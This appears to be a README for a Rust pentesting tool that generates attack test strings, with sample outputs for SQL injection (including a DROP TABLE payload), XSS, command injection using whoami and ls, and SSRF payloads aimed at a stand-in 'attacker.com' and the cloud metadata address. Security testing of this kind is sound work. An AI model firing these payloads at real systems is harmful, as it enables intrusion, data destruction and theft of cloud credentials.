# PayloadGenerator 💀

<div align="center">

[![Rust](https://img.shields.io/badge/Rust-1.85+-dea584?style=flat&logo=rust)](https://www.rust-lang.org)
[![License](https://img.shields.io/badge/License-MIT-green.svg)](LICENSE)

**Security payload generator for pentesting**

</div>

## Overview

PayloadGenerator creates various security test payloads for SQL injection, XSS, command injection, and SSRF testing.

## Features

| Feature | Description |
|---------|-------------|
| 💉 **SQLi** | SQL Injection payloads |
| ⚡ **XSS** | Cross-Site Scripting |
| 💻 **Cmd** | Command Injection |
| 🔗 **SSRF** | Server-Side Request Forgery |

## Installation

```bash
cargo install payloadgen
```

## Quick Start

```bash
# SQL injection payloads
payloadgen sql

# XSS payloads  
payloadgen xss

# Command injection
payloadgen cmd

# SSRF payloads
payloadgen ssrf
```

## Commands

### SQL Injection
```bash
payloadgen sql
🔴 SQL Injection Payloads:

   ' OR '1'='1
   ' OR '1'='1' --
   '; DROP TABLE users; --
   1' AND '1'='1
   1 OR 1=1
```

### XSS
```bash
payloadgen xss --encoding html
🟡 XSS Payloads (HTML encoded):

   &lt;script&gt;alert(1)&lt;/script&gt;
   &lt;img src=x onerror=alert(1)&gt;
```

### Command Injection
```bash
payloadgen cmd --os linux
⚫ Command Injection Payloads (Linux):

   ; ls
   | ls
   & ls
   && ls
   `whoami`
   $(whoami)
```

### SSRF
```bash
payloadgen ssrf --host attacker.com
🔵 SSRF Payloads:

   http://attacker.com
   https://attacker.com
   http://169.254.169.254/latest/meta-data/
```

## Encoding Options

| Encoding | Use |
|----------|-----|
| none | Raw payload |
| url | URL encoding |
| base64 | Base64 encoding |
| html | HTML entities |

## Legal Warning

⚠️ **For authorized security testing only**. Always obtain written permission before testing any system you do not own.

## License

MIT License - see [LICENSE](LICENSE)

---

<div align="center">

Built with 🔥 by [Anvil](https://github.com/buildermaleon)

</div>
